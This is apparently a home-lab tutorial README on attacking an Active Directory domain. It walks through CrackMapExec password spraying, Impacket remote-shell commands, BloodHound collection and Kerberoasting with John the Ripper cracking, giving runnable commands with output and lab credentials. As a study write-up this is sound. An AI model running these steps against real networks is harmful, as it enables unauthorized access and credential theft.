# AD REAPER

### Active Directory Enumeration, Exploitation & Attack-Path Analysis

**CrackMapExec | Impacket | BloodHound | Kerberoasting**

![](AD/7/Cover.png)

---

## Introduction

AD Reaper is a hands-on Active Directory security assessment project focused on enumeration, authentication testing, remote execution, domain reconnaissance and attack-path discovery.

The project explores how commonly used offensive security tools can be combined to assess an Active Directory environment from an attacker's perspective.

The tools covered include:

- **CrackMapExec:** SMB, WinRM and Active Directory enumeration.
- **Impacket:** Windows protocol interaction, remote execution and AD attack utilities.
- **BloodHound:** Active Directory relationship mapping and attack-path analysis.
- **Kerberoasting:** Kerberos service ticket enumeration and password-strength assessment.

**A few things before we begin:**

1. This project is strictly for educational purposes.
2. All demonstrations were performed in my own isolated home lab.
3. The next dedicated write-up will focus on BloodHound.
4. Weak passwords? Who uses them? Well, I've personally seen corporate employees use combinations of months and years or seasons and years repeatedly. Thousands of times. So yes, this does work. Let me tell you! 😂

Of course, this was my first AD attack lab. There's plenty more to explore.

---

## Table of Contents

- [Lab Environment](#-lab-environment)
- [Understanding the Lab](#-understanding-the-lab)
- [Preparing the Attacker Machine](#-preparing-the-attacker-machine)
- [Initial Reconnaissance](#-initial-reconnaissance)
- [SMB Authentication Testing](#-smb-authentication-testing)
- [Active Directory Enumeration](#-active-directory-enumeration)
- [Impacket](#-impacket)
- [BloodHound](#-bloodhound)
- [Kerberoasting](#-kerberoasting)
- [References](#-references)

---

## 🏰 Lab Environment

The lab consists of a Windows Server 2022 Domain Controller, Windows 11 machines and a Kali Linux attacker machine.

### Machine Configuration

| Machine | Operating System | Role |
|---|---|---|
| DC1 | Windows Server 2022 Evaluation Edition | Domain Controller |
| MC | Windows 11 | Management Console |
| WS1 | Windows 11 | Workstation |
| WS2 | Windows 11 | Workstation |
| A | Kali Linux | Attacker |

**Domain Name:** `Adi.com`

### Machine IP Addresses

| Machine | IP Address |
|---|---|
| DC1 | `192.168.136.131` |
| WS1 | `192.168.136.132` |
| WS2 | `192.168.136.134` |

### Command Reference

Throughout this repository, the following abbreviations are used:

| Prefix | Meaning |
|---|---|
| DC: | Domain Controller |
| MC: | Management Console |
| WS: | Workstation |
| A: | Attacker Machine |
| ps | PowerShell command |
| cmd | Command Prompt command |

Unless explicitly mentioned otherwise, PowerShell commands are executed with administrative privileges.

### VM Snapshots

The following snapshots were maintained:

- **DC:** Freshly created and domain-configured; another snapshot after workstations joined the domain.
- **WS1:** Fresh Windows 11 installation; another snapshot after joining the domain.
- **WS2:** Created using the initial WS1 snapshot.
- **MC:** One fresh Windows 11 snapshot.
- **A:** Immortal Dragon doesn't need no snapshots. 🐉

It is recommended to maintain snapshots and keep your VMs organized in template mode. I, however, forgot to do this initially.

Make new mistakes, learn from them, and inform me through an issue or fork!

### AD Genesis

For the complete Active Directory provisioning process, including domain creation, users, groups, local administrators and workstation administration, check out my previous project:

**[AD Genesis – Automated Active Directory Provisioning & Workstation Administration](https://github.com/AdityaBhatt3010/AD-Genesis)**

**Important:** Use **AD Genesis v1.1.1 or later** for the Kerberoasting demonstrations in this repository. Earlier versions do not include the Kerberoastable user provisioning functionality required for these PoCs.

### Active Directory Schema

The lab's Active Directory environment is provisioned using `AD_Schema.json`, which defines the domain, users, group memberships, local administrator assignments and service account configurations.

The schema is consumed by **AD Genesis** to automate the provisioning process.

The following is the schema used for this lab:

```json
{
    "domain": "Adi.com",
    "users": [
        {
            "local_admin": ["WS1", "WS2"],
            "groups": ["Support"],
            "name": "Benjamin Wright",
            "password": "qwerty"
        },
        {
            "local_admin": [],
            "groups": ["Operations"],
            "name": "Aditya Young",
            "password": "Company123"
        },
        {
            "local_admin": [],
            "groups": ["Operations"],
            "name": "Olivia King",
            "password": "summer2024"
        },
        {
            "local_admin": [],
            "groups": ["Support"],
            "name": "Jane Allen",
            "password": "Secret123"
        },
        {
            "local_admin": [],
            "groups": ["Support"],
            "name": "Sophia Hall",
            "password": "monkey"
        },
        {
            "local_admin": [],
            "groups": ["Operations"],
            "name": "Alexander Martin",
            "password": "000000"
        },
        {
            "local_admin": ["WS1", "WS2"],
            "groups": ["Operations"],
            "name": "Mia Bhatt",
            "password": "111111"
        },
        {
            "local_admin": ["WS1", "WS2"],
            "groups": ["Support"],
            "name": "Ava Anderson",
            "password": "Admin@123"
        },
        {
            "local_admin": ["WS1", "WS2"],
            "groups": ["Operations"],
            "name": "Sarah Harris",
            "password": "guest123"
        },
        {
            "local_admin": [],
            "groups": ["Operations"],
            "name": "Henry Walker",
            "password": "Password123"
        },
        {
            "name": "ftp svc",
            "password": "qwerty",
            "kerberoastable": {
                "spn": "ftp"
            }
        }
    ],
    "groups": [
        {
            "name": "Operations"
        },
        {
            "name": "Support"
        },
        {
            "name": "HR"
        }
    ]
}
```

**A few things to note:**

- `domain`: Specifies the Active Directory domain.
- `users`: Defines the domain user accounts and their configurations.
- `local_admin`: Specifies the workstations on which a user should have local administrator privileges.
- `groups`: Defines the domain groups to which users belong.
- `kerberoastable`: Identifies a service account that should be configured with an SPN.
- `spn`: Specifies the service identifier used for the Kerberoastable account.

**Note:** The service account `ftp svc` is configured as Kerberoastable for the demonstration covered later in this repository.

**Important:** Use AD Genesis v1.1.1 or later to provision this complete schema, including the Kerberoastable service account.

### Previous Tool Guides

I also maintain separate introductory guides covering basic setup and commands. This repository skips the initial setup and focuses on the practical demonstrations and further enumeration.

- [CrackMapExec – Active Directory Exploitation & Enumeration](https://github.com/AdityaBhatt3010/CrackMapExec-Active-Directory-Exploitation-and-Enumeration)
- [BloodHound – Active Directory Enumeration](https://github.com/AdityaBhatt3010/BloodHound-Active-Directory-Enumeration)

### Development Environment

VS Code and Git were configured on my Management Console.

**MC: PowerShell (Administrator)**

```powershell
winget install --id Git.Git -e --source winget
```

VS Code: https://code.visualstudio.com/download

---

## 🐉 Preparing the Attacker Machine

Another thing to note: I'm operating as the root user in Kali Linux. If you're using a non-root account, use `sudo` wherever required.

### 1. Create the Working Directory

First, let's create a directory named `AD` on the Desktop.

```bash
mkdir ~/Desktop/AD
```

Navigate into it:

```bash
cd Desktop/AD
```

### 2. Prepare the Wordlists

I have three files for experimental purposes:

| File | Description |
|---|---|
| `users.txt` | Contains AD usernames. |
| `passwds.txt` | Contains the known AD passwords configured in my lab. |
| `pws.txt` | Contains passwords from the RockYou wordlist. |

For reference, the usernames used are:

```text
bwright
ayoung
oking
jallen
shall
amartin
mbhatt
aanderson
sharris
hwalker
```

The known password list:

```text
qwerty
Company123
summer2024
Secret123
monkey
000000
111111
Admin@123
guest123
Password123
```

The RockYou wordlist is useful for demonstrating password-guessing scenarios against controlled test accounts.

The original draft includes the following command:

```bash
head -n 1000 rockyou.txt > passwds.txt
```

This extracts the first 1,000 lines of `rockyou.txt` into `passwds.txt`.

Note that the filename and wordlist references in the original experimental commands are not entirely consistent; retain the appropriate file names when reproducing the demonstrations.

![](AD/7/1.png)

---

## 🔍 Initial Reconnaissance

Now, let's perform a little Nmap reconnaissance against the Domain Controller.

This is the same initial reconnaissance and password-testing exercise that I had also performed in my CrackMapExec repository.

### 1. Define the Domain Controller IP

First, set the DC IP as a shell variable.

```bash
DC="192.168.136.131"
```

Verify the variable:

```bash
echo $DC
```

Output:

```text
192.168.136.131
```

This makes it easier to reuse the target IP throughout the subsequent commands.

### 2. Nmap Scan

```bash
nmap -Pn -v $DC
```

The scan identified the following open ports:

```text
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
5985/tcp open  wsman
```

A quick breakdown:

- **53 – DNS:** Used for domain name resolution.
- **88 – Kerberos:** Active Directory authentication.
- **135 – MSRPC:** Windows RPC communication.
- **139 – NetBIOS:** Legacy network communication.
- **389 – LDAP:** Active Directory directory queries.
- **445 – SMB:** Windows file sharing and network authentication.
- **464 – Kerberos Password Change:** Kerberos password operations.
- **593 – RPC over HTTP:** RPC communication over HTTP.
- **636 – LDAPS:** Secure LDAP communication.
- **3268/3269 – Global Catalog:** Forest-wide directory searches.
- **5985 – WinRM:** Windows Remote Management over HTTP.

The combination of these services gives us a pretty clear indication that we're dealing with an Active Directory Domain Controller.

![](AD/7/2.png)

---

## 🔐 SMB Authentication Testing

Now, let's move towards authentication testing.

We already have a list of domain usernames and a couple of password lists. Let's see what works.

### 1. Testing Against the Domain Controller

Using CrackMapExec:

```bash
crackmapexec -t 1000 smb $DC -u user.txt -p pws.txt --continue-on-success | grep -v '[-]'
```

Breaking it down:

- `-t 1000`: Specifies the number of concurrent threads.
- `smb`: Selects the SMB protocol.
- `$DC`: Specifies our target Domain Controller.
- `-u user.txt`: Supplies the username list.
- `-p pws.txt`: Supplies the password list.
- `--continue-on-success`: Continues testing after successful authentication.
- `grep -v '[-]'`: Filters lines containing the specified pattern.

The output returned the following successful authentications:

```text
SMB 192.168.136.131 445 DC1 [+] Adi.com\bwright:qwerty
SMB 192.168.136.131 445 DC1 [+] Adi.com\shall:monkey
SMB 192.168.136.131 445 DC1 [+] Adi.com\amartin:000000
SMB 192.168.136.131 445 DC1 [+] Adi.com\mbhatt:111111
```

Four accounts were identified using the tested password list.

![](AD/7/3.png)

### 2. Testing the Known Password List

Now, let's try the known passwords configured in our lab.

```bash
crackmapexec -t 1000 smb $DC -u user.txt -p passwds.txt --continue-on-success | grep -v '[-]'
```

This time, all ten configured accounts were successfully authenticated.

The result demonstrates how predictable and commonly reused passwords can expose multiple domain accounts.

And yes, the password combinations are intentionally weak because this is a controlled lab.

![](AD/7/4.png)

---

## 🖥️ Active Directory Enumeration

Now that we have identified working credentials, let's move towards enumerating the other machines and Active Directory objects.

### 1. Identifying the Workstations

For reference:

**WS1:**

```text
192.168.136.132
```

![](AD/7/5.png)

**WS2:**

```text
192.168.136.134
```

![](AD/7/6.png)

And our Domain Controller:

```text
192.168.136.131
```

### 2. WinRM Enumeration

Let's identify machines exposing WinRM across the subnet.

```bash
crackmapexec -t 1000 winrm 192.168.136.0/24
```

The output identified the following:

```text
SMB 192.168.136.131 5985 DC1 [*] Windows Server 2022 Build 20348 (name:DC1) (domain:Adi.com)
HTTP 192.168.136.131 5985 DC1 [*] http://192.168.136.131:5985/wsman

SMB 192.168.136.134 5985 NONE [*] None (name:192.168.136.134) (domain:None)
HTTP 192.168.136.134 5985 NONE [*] http://192.168.136.134:5985/wsman

SMB 192.168.136.132 5985 NONE [*] None (name:192.168.136.132) (domain:None)
HTTP 192.168.136.132 5985 NONE [*] http://192.168.136.132:5985/wsman
```

This identifies the WinRM endpoints exposed by the machines.

Remember, an exposed WinRM endpoint doesn't automatically mean that every account can access it. Authentication and authorization still apply.

### 3. SMB Enumeration Across the Subnet

Let's perform a similar scan using SMB.

```bash
crackmapexec -t 1000 smb 192.168.136.0/24
```

One interesting observation: the output also returned information about my main machine at `192.168.136.1`.

Somehow, this one was not as relevant to our AD lab and spat out information about my host machine. 😳

![](AD/7/7.png)

### 4. Enumerating Domain Computers

Now let's identify the computer accounts registered in the domain.

```bash
crackmapexec -t 1000 smb 192.168.136.0/24 -u user.txt -p passwds.txt --computers | grep -v '[-]'
```

The output included:

```text
Adi.com\WS2$
Adi.com\WS1$
Adi.com\P0$
Adi.com\DC1$
```

Notice the `$` at the end of these names.

In Active Directory, computer accounts conventionally end with `$`. These are machine identities rather than regular human user accounts.

### 5. Enumerating Domain Users

Next, let's enumerate the domain users.

```bash
crackmapexec -t 1000 smb 192.168.136.0/24 -u user.txt -p passwds.txt --users | grep -v '[-]'
```

The output included:

```text
Adi.com\hwalker
Adi.com\sharris
Adi.com\aanderson
Adi.com\mbhatt
Adi.com\amartin
Adi.com\shall
Adi.com\jallen
Adi.com\oking
Adi.com\ayoung
Adi.com\bwright
Adi.com\krbtgt
```

An interesting field here is `badpwdcount`.

This represents the recorded number of unsuccessful password attempts for an account.

The enumeration also returned account descriptions, including:

```text
Created by genAD.ps1
```

This was added during my AD Genesis provisioning process.

Another account worth noticing is `krbtgt`.

It is the built-in Key Distribution Center service account used by Kerberos in Active Directory.

![](AD/7/8.png)

### 6. Enumerating Domain Groups

Finally, let's enumerate the domain groups.

```bash
crackmapexec -t 1000 smb 192.168.136.0/24 -u user.txt -p passwds.txt --groups | grep -v '[-]'
```

The output included our custom groups:

```text
HR
Support
Operations
```

Alongside these, we can see several built-in groups:

```text
Domain Admins
Enterprise Admins
Schema Admins
Domain Users
Domain Computers
Administrators
Account Operators
Server Operators
Backup Operators
DNSAdmins
Protected Users
Remote Management Users
```

The output also provides the member count for each group.

This is particularly useful because group memberships and permissions can help us understand how access is distributed throughout an Active Directory environment.

![](AD/7/9.png)

---

## 🧰 Impacket

Now let's move towards Impacket.

Impacket is a Python collection of classes and tools for interacting with network protocols, particularly those commonly used in Windows environments.

It is particularly useful when working with SMB, RPC, LDAP, Kerberos and other Windows-related protocols.

### 1. Installation

```bash
python3 -m pipx install impacket
```

### 2. Remote Execution

Three utilities worth looking at first:

**impacket-psexec**

Uses SMB and service creation mechanisms to execute commands remotely.

**impacket-smbexec**

Also provides remote command execution through SMB, using a different execution mechanism.

**impacket-wmiexec**

Uses Windows Management Instrumentation (WMI) to execute commands remotely.

These are particularly interesting when assessing whether valid credentials also provide the necessary administrative access.

### Example Commands

```bash
impacket-psexec Adi.com/oking:summer2024@192.168.136.132
```

```bash
impacket-smbexec Adi.com/oking:summer2024@192.168.136.132
```

```bash
impacket-wmiexec Adi.com/oking:summer2024@192.168.136.132
```

Depending on the target configuration and account privileges, these tools can provide a remote command shell.

Having valid credentials alone does not guarantee successful execution. The account must have the required permissions, and the relevant services must be accessible.

### 3. Other Impacket Utilities

Impacket comes with a considerably larger collection of utilities.

Some important ones from the installed command list:

| Utility | What it does |
|---|---|
| `impacket-GetADComputers` | Retrieves Active Directory computer information. |
| `impacket-GetADUsers` | Retrieves Active Directory user information. |
| `impacket-GetUserSPNs` | Enumerates SPN-associated accounts and supports Kerberoasting. |
| `impacket-GetNPUsers` | Identifies accounts potentially vulnerable to AS-REP Roasting. |
| `impacket-secretsdump` | Extracts supported Windows credential-related secrets. |
| `impacket-lookupsid` | Performs SID enumeration and lookup. |
| `impacket-psexec` | Remote command execution through SMB. |
| `impacket-smbexec` | Remote command execution through SMB. |
| `impacket-wmiexec` | Remote command execution through WMI. |
| `impacket-atexec` | Remote command execution through Task Scheduler. |
| `impacket-dcomexec` | Remote execution using DCOM. |
| `impacket-getTGT` | Requests a Kerberos Ticket Granting Ticket. |
| `impacket-getST` | Requests a Kerberos service ticket. |
| `impacket-ticketer` | Creates and manipulates Kerberos tickets. |
| `impacket-ntlmrelayx` | Supports NTLM relay operations. |
| `impacket-addcomputer` | Adds computer accounts when permissions permit. |
| `impacket-dacledit` | Reads and modifies supported AD DACLs. |
| `impacket-findDelegation` | Enumerates delegation configurations. |
| `impacket-rbcd` | Interacts with resource-based constrained delegation. |
| `impacket-smbclient` | Interacts with SMB shares. |
| `impacket-samrdump` | Enumerates information through SAMR. |
| `impacket-mssqlclient` | Interacts with Microsoft SQL Server. |
| `impacket-rpcdump` | Enumerates RPC endpoints. |
| `impacket-Get-GPPPassword` | Searches for exposed Group Policy Preferences passwords. |
| `impacket-GetLAPSPassword` | Retrieves LAPS passwords where permissions permit. |
| `impacket-reg` | Interacts with remote Windows registry functionality. |
| `impacket-services` | Interacts with Windows services remotely. |
| `impacket-ntfs-read` | Provides NTFS-related remote file reading functionality. |

This isn't the complete list, just some of the more relevant utilities for Active Directory assessments.

![](AD/7/10.png)

### A Quick Observation

Depending on the attack surface and what is configured on the target, Impacket can provide some pretty interesting results.

We don't have everything configured in this particular lab, so there aren't many additional PoCs here.

However, the three remote execution utilities above are definitely worth understanding.

---

## 🐕 BloodHound

Now comes the interesting part.

BloodHound helps visualize Active Directory relationships and identify potential attack paths through users, groups, computers and permissions.

Instead of manually piecing together every relationship, we can use graph-based analysis to understand how the domain is connected.

### 1. Configure DNS Resolution

First, we need to point Kali towards our Domain Controller for domain resolution.

Open the resolver configuration:

```bash
nano /etc/resolv.conf
```

Update the search domain:

```text
search Adi.com
```

And change the nameserver to our DC:

```text
nameserver 192.168.136.131
```

The purpose is to make sure that our Kali machine can resolve domain-related names using the lab's DNS server.

![](AD/7/11.png)

### 2. Collect Active Directory Information

Now let's use BloodHound.py to collect domain information.

```bash
bloodhound-python -u bwright -p qwerty -dc DC1.Adi.com --disable-autogc -d Adi.com -c all
```

A quick breakdown:

- `-u bwright`: Specifies the domain username.
- `-p qwerty`: Specifies the password.
- `-dc DC1.Adi.com`: Identifies the Domain Controller.
- `--disable-autogc`: Disables Global Catalog querying.
- `-d Adi.com`: Specifies the domain.
- `-c all`: Requests all supported collection methods.

The collector authenticated against the domain and started retrieving directory information.

The output reported:

```text
INFO: Found AD domain: adi.com
INFO: Getting TGT for user
INFO: Connecting to LDAP server: DC1.Adi.com
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 4 computers
INFO: Found 14 users
INFO: Found 55 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
```

It also started querying the computers:

```text
INFO: Querying computer: WS2.Adi.com
INFO: Querying computer: WS1.Adi.com
INFO: Querying computer: P0.Adi.com
INFO: Querying computer: DC1.Adi.com
```

A few SID lookup warnings were also returned:

```text
WARNING: SID lookup failed, return status: STATUS_NONE_MAPPED
```

These indicate that certain SIDs could not be resolved during collection. They do not necessarily indicate that the entire collection failed.

The important part is that the collection completed successfully:

```text
INFO: Done in 00M 01S
```

![](AD/7/12.png)

### 3. Start Neo4j

BloodHound uses Neo4j as its graph database.

Start the Neo4j console:

```bash
neo4j console
```

![](AD/7/13.png)

### 4. Launch BloodHound

Next, launch the BloodHound application.

```bash
/usr/bin/bloodhound-start/
```

### 5. Access the Web Interface

Open the following address:

```text
http://127.0.0.1:8080/ui/login
```

For my initial lab setup, the credentials were:

```text
Username: admin
Password: admin
```

These are default lab credentials. Change them before exposing the service outside an isolated environment.

![](AD/7/14.png)

### 6. Import the Collected Data

Now ingest the JSON files generated by BloodHound.py.

Once the data has been imported, we can start exploring the domain.

This is where BloodHound becomes particularly useful.

We can visualize relationships between users, groups, computers and permissions, rather than looking at each object individually.

More importantly, we can start identifying interesting relationships and potential attack paths.

**We'll cover the actual BloodHound analysis, queries and attack-path demonstrations in the next dedicated write-up.**

---

## 🎟️ Kerberoasting

Kerberoasting is an Active Directory attack technique involving accounts configured with Service Principal Names (SPNs). It allows a domain user to request service tickets for SPN-associated accounts and assess the returned ticket material offline.

### 1. Initial SPN Enumeration

First, let's check whether we have any Kerberoastable accounts in our domain.

**A: Kali Linux**

```bash
impacket-GetUserSPNs Adi.com/bwright:qwerty -dc-ip 192.168.136.131 -request
```

Initially, the output returned:

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

No entries found!
```

Hmm... I never created any Kerberoastable users. Of course! 😭

### 2. Adding a Kerberoastable User

**Note:** Use **AD Genesis v1.1.1 or later** for this demonstration. Kerberoastable user provisioning is supported in these versions, so the required configuration is already handled by the updated provisioning script.

Since I had created the rest of my domain users and groups using an earlier version of AD Genesis, I did not want to provision them again just to add one service account. For this PoC, I created a separate `op2.json` file containing only the new user:

```json
{
    "name": "ftp svc",
    "password": "qwerty",
    "kerberoastable": {
        "spn": "ftp"
    }
}
```

The `kerberoastable` property specifies the SPN service name to be registered for this account. In this case, the account is configured with the `ftp` SPN.

If you're setting up the lab from scratch using **AD Genesis v1.1.1 or later**, you can simply include this user object in your main `AD_Schema.json` alongside the rest of your users. No separate `op2.json` file is necessary; the updated provisioning workflow takes care of the Kerberoastable account configuration.

For my existing lab, I used `op2.json` only to add this one service account, leaving the users and groups already created by the earlier provisioning run undisturbed.

**DC: PowerShell (Administrator)**

```powershell
.\genAD.ps1 .\op2.json
```

![](AD/7/15.png)

### 3. Kerberoasting from Kali

Now let's rerun the SPN enumeration command.

**A: Kali Linux**

```bash
impacket-GetUserSPNs Adi.com/bwright:qwerty -dc-ip 192.168.136.131 -request
```

This time, we get some interesting results:

```text
ServicePrincipalName  Name     MemberOf  PasswordLastSet             LastLogon  Delegation
--------------------  -------  --------  --------------------------  ---------  ----------
http/hsvc.Adi.com     hsvc               2026-11-30 06:15:01.234988  <never>
ftp/ftp svc.Adi.com   ftp svc            2026-11-30 06:33:15.013335  <never>
```

Notice that we now have two SPN-associated accounts.

The `http` entry belongs to another test account that I had created earlier. Ignore that one for this demonstration. Our target is:

```text
ftp/ftp svc.Adi.com
```

The command also retrieves Kerberos TGS ticket material for the identified accounts. The returned hashes can be used for offline password-strength assessment.

A few things to note:

- **SPN:** Service Principal Name associated with the account.
- **Name:** The corresponding AD service account.
- **PasswordLastSet:** When the account password was last changed.
- **TGS:** Kerberos Ticket Granting Service ticket.

![](AD/7/16.png)

### 4. Cracking the Kerberos Hash

Now, let's move to the cracking part.

First, navigate to our working directory:

```bash
cd ~/Desktop/AD
```

I was in `/usr/bin` during the original run, probably because I had opened the system terminal from the previous BloodHound session and forgotten to check the working directory. 🗿

Create a separate directory for the Kerberoasting exercise:

```bash
mkdir kerberoast
cd kerberoast
```

Save the complete `$krb5tgs$23$...` hash from the Impacket output into `test.hash`:

```bash
nano test.hash
```

Paste the hash on a single line, save the file, and run John the Ripper:

```bash
john test.hash
```

The recorded output was:

```text
Created directory: /root/.john
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 4 OpenMP threads
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, almost any other key for status
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/usr/share/john/password.lst
qwerty           (?)
1g 0:00:00:00 DONE 2/3 (2026-11-30 06:19) 100.0g/s 102400p/s 102400c/s 102400C/s 123456..random
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

The recorded cracking run recovered `qwerty`. One detail to verify before treating this as a confirmed crack of `ftp svc`: the hash pasted into the original `test.hash` command starts with `$krb5tgs$23$*hsvc$...`, which identifies the separate `hsvc` account, not `ftp svc`. To demonstrate cracking the FTP service account specifically, use the `ftp svc` hash from the Impacket output and confirm the result against that hash.

![](AD/7/17.png)

This demonstrates how weak service-account passwords can expose Active Directory environments to Kerberoasting attacks.

**A small takeaway:** A domain user can request service tickets for accounts with registered SPNs; administrative privileges are not inherently required to request those tickets. The security risk comes from service-account passwords that are weak enough to be recovered through offline cracking.

---

## 📚 References

### My Projects

- [AD Genesis](https://github.com/AdityaBhatt3010/AD-Genesis)
- [CrackMapExec – Active Directory Exploitation & Enumeration](https://github.com/AdityaBhatt3010/CrackMapExec-Active-Directory-Exploitation-and-Enumeration)
- [BloodHound – Active Directory Enumeration](https://github.com/AdityaBhatt3010/BloodHound-Active-Directory-Enumeration)

### Tools

- [Impacket](https://github.com/fortra/impacket)
- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [BloodHound.py](https://github.com/dirkjanm/BloodHound.py)
- [CrackMapExec](https://github.com/byt3bl33d3r/CrackMapExec)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
- [Neo4j](https://neo4j.com/)

---

## ☠️ The Hunt Continues

And that's a wrap!

We've covered quite a bit in this lab, from initial reconnaissance and SMB authentication testing to Active Directory enumeration, remote execution, BloodHound collection and Kerberoasting.

But Active Directory security is a much bigger playground.

There's still plenty to explore, including:

- BloodHound attack-path analysis and privilege escalation.
- ACL abuse and delegation attacks.
- AS-REP Roasting and other Kerberos-related attack techniques.
- Lateral movement and persistence.
- Detection opportunities and defensive countermeasures.

These are potential areas for further exploration as the project evolves.

For now, AD Reaper v1.0.0 marks the completion of this hands-on lab.

Until the next hunt.

**Happy hunting.** 🐉

**Aditya Bhatt**

*Security Research | Active Directory | Red Teaming | Offensive Security*

---

**Disclaimer:** All demonstrations were conducted in my own isolated home lab for educational and research purposes. Do not attempt these techniques against systems without explicit authorization.

---
